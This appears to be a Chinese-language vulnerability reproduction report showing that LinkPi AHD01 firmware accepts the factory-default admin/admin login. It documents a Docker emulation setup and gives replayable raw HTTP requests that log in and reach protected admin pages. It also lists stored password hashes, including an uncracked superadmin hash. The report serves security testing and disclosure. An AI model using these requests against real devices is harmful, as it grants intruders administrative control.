# VULN-default-admin-creds —— LinkPi AHD01 20260930 出厂默认管理员凭据 `admin/admin` 可直接登录管理后台（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi AHD01（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`）
- 组件：Web 登录 `/link/action.php`（`Link\Api\Common::login`）
- 根因：
  - `/link/config/passwd.json` 出厂 `admin` 的口令哈希为 md5("admin") = `21232f297a57a5a743894a0e4a801fc3`，且未强制首次改密。
  - 登录接口 `/link/action.php`（`u=admin&p=admin`）直接下发会话 Cookie。
- 触发：`POST /link/action.php`，`u=admin&p=admin` → 302 到 `/dashboard.php` 并带 Set-Cookie；用该 Cookie 访问 `/dashboard.php` 与 `/sys.php` 200。
- 可观察现象（实测）：
  - 错误口令登录后 `/dashboard.php` 仍 302 登录（对照组）。
  - admin/admin 登录后 `/dashboard.php` 与 `/sys.php` 返回 200（会话有效）。
- 证据：`evidence/VULN-default-admin-creds.pcap`（106 帧，sha256 `021ea079374edd709eda63553c5688796ecf38484c4c7d30deb0f71a2981160c`）、`poc/VULN-default-admin-creds.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（出厂默认）。
- 触发条件：访问 Web 端口 80。
- 不覆盖：`superadmin` 的默认口令（hash `8136684ebace0b40094d37aecf66269f` 未破解）；设备首次开机初始化流程是否在真机提示改密（未验证）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-ahd01-20260930.zip`（61,583,255 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-ahd01-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`602eea01f447809aaac3754586a649d55fa76ab49c89692c6bbbe403190a3dba`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 164009923）sha256：`5339b12183e64d10ad4cc71167dba1cc052ebdcded13b463507503731c53e559`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI 20260930 逐字节一致（与 ENC1 比对仅 ENC1 多 `mixer/`）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 MINI 20260930 一致，仅 `app.sh` 的默认（非 developer）分支少 `/link/bin/onvif/wsdd` 与 `/link/bin/onvif/onvif_srvd` 两行（`start_monitor()` 因之不启动 onvif）；
    与 ENC1V3 相比另差 `init/chip.sh`（HI3516CV610 初始化）与 `uvc.sh`。`/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-ahd01:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
     AHD01 是 AHD 输入机型（`hardware.json` `interfaceV[0].name=AHD`、`board.json` 解码 `ARK7128`），
     MINI 是 HDMI 输入（`IT6801`）；rootfs 与 MINI 20260930 除 11 个配置文件（board/hardware/config/group/fac
     与 `app.sh`）外逐字节一致。
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 / MINI 字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1）——`tar` 拒绝符号链接成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端，
     Monitor 入口在本机不可达；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_ahd01_20260930 linkpi-ahd01:20260930
PORT=$(docker port linkpi_ahd01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-default-admin-creds.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-default-admin-creds \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/action.php` | 302 |  |
| 31 | `GET /dashboard.php` | 302 |  |
| 44 | `POST /link/action.php` | 302 |  |
| 57 | `GET /dashboard.php` | 200 |  |
| 79 | `GET /sys.php` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：无会话访问 `/dashboard.php`

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-da087c4ee92beb471eca411a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=69d6d768b19dfabb082aa6c95076f70b; path=/
Location: /login.php
```

### 第 2 步：对照：错误口令登录

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 41
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-da087c4ee92beb471eca411a
Connection: close

username=admin&password=wrongpass-control
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=6aae8281d55b1347870ee724546db0fc; path=/
Location: /login.php?u=e
```

### 第 3 步：触发：`admin/admin` 默认口令登录（302 + `Set-Cookie: PHPSESSID=…`）

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 29
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-da087c4ee92beb471eca411a
Connection: close

username=admin&password=admin
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=d60fc1f00429877a90cac8347806a75d; path=/
Location: /dashboard.php
```

### 第 4 步：重放：带该 Cookie 请求 `/dashboard.php` → 200

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=d60fc1f00429877a90cac8347806a75d
X-Repro-Nonce: RV-da087c4ee92beb471eca411a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
 <head>
     
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" con…
```

### 第 5 步：重放：带该 Cookie 请求 `/sys.php` → 200

```http
GET /sys.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=d60fc1f00429877a90cac8347806a75d
X-Repro-Nonce: RV-da087c4ee92beb471eca411a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

## 5. 判定依据（证据）

- `evidence/VULN-default-admin-creds.pcap`：**106 帧**；sha256 `021ea079374edd709eda63553c5688796ecf38484c4c7d30deb0f71a2981160c`
- nonce：`RV-da087c4ee92beb471eca411a`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57145`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php without session -> 302 /login.php: HTTP 302 Location='/login.php'` |
| PASS | `control: wrong password -> login.php?u=e and cookie is not authenticated: login HTTP 302 Location='/login.php?u=e'; dashboard with bad cookie HTTP 302` |
| PASS | `trigger: POST /link/action.php admin/admin redirects to /dashboard.php with a session: HTTP 302 Location='/dashboard.php' Set-Cookie='d60fc1f00429877a90cac8347806a75d'` |
| PASS | `replay: GET /dashboard.php with the default-cred session -> 200: HTTP 200 body[:80]='<!doctype html>\r\n<html lang="uft-8">\r\n <head>\r\n     \n<meta charset="utf-8">\n<met'` |
| PASS | `replay: GET /sys.php (session-protected page) -> 200: HTTP 200 body[:80]='<!doctype html>\n<html lang="uft-8">\n<head>\n    \n<meta charset="utf-8">\n<meta nam'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- superadmin 口令破解。
- 真机首次开机向导。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-default-admin-creds.md`
